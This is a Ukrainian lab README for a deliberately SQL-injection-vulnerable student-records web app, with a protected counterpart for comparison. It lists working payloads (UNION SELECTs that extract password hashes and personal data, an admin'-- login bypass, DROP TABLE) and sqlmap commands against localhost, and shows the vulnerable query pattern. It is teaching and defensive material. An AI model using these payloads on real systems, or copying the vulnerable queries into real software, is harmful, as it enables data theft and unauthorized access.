# Лабораторна робота №6. Етичний хакінг власного застосунку

Навчальний вебзастосунок «Деканат» з базою персональних даних (SQLite) у двох версіях:
уразливій до SQL-ін'єкцій і захищеній параметризованими запитами. Потрібен лише Python 3.8+.

## Запуск

```bash
python3 sqli_app.py init    # створити students.db (12 студентів, 3 користувачі; seed «Міхєєв07042005»)
python3 sqli_app.py serve   # http://127.0.0.1:8066 — лише локально!
python3 sqli_app.py demo    # усі атаки на обидві версії в консолі
python3 sqli_app.py log     # журнал спроб атак
```

## Що де

| Шлях | Версія | Запит |
| --- | --- | --- |
| `/vuln/search?q=` | уразлива | `... WHERE full_name LIKE '%{q}%'` (f-рядок) |
| `/vuln/login` | уразлива | `... WHERE login = '{login}' AND password_hash = '...'` |
| `/safe/search?q=` | захищена | `... WHERE full_name LIKE ? ESCAPE '\'` |
| `/safe/login` | захищена | `... WHERE login = ? AND password_hash = ?` |
| `/log` | — | журнал спроб ін'єкцій (`attack_log`) |

## Payload'и для перевірки

- пошук: `' OR '1'='1` — усі студенти;
- пошук: `zzz' UNION SELECT login, role, password_hash FROM users--` — хеші паролів;
- пошук: `zzz' UNION SELECT full_name, birth_date, phone FROM students--` — приховані дати та телефони;
- пошук: `zzz' UNION SELECT name, type, sql FROM sqlite_master--` — структура БД;
- вхід: `admin'--` (будь-який пароль) — вхід адміністратором;
- `x'; DROP TABLE users; --` — sqlite3 відхиляє (один оператор за раз), але помилка СУБД видна.

На `/safe/...` усі вони дають 0 рядків / відмову.

SQLMap (`pip install sqlmap`):
```bash
sqlmap -u "http://127.0.0.1:8066/vuln/search?q=test" -p q --batch --dbms=SQLite --tables
sqlmap -u "http://127.0.0.1:8066/safe/search?q=test" -p q --batch --dbms=SQLite
```

Додатковий захист: екранування `%`/`_` у LIKE, ліміт 64 символи, без тексту помилок СУБД, SHA-256 паролів, журнал атак.

`screenshots/`: 01–11 — вебінтерфейс, 12 — `demo`, 13–15 — SQLMap.

Під час розробки використовувався ШІ-асистент Claude (див. розділ 4 звіту).
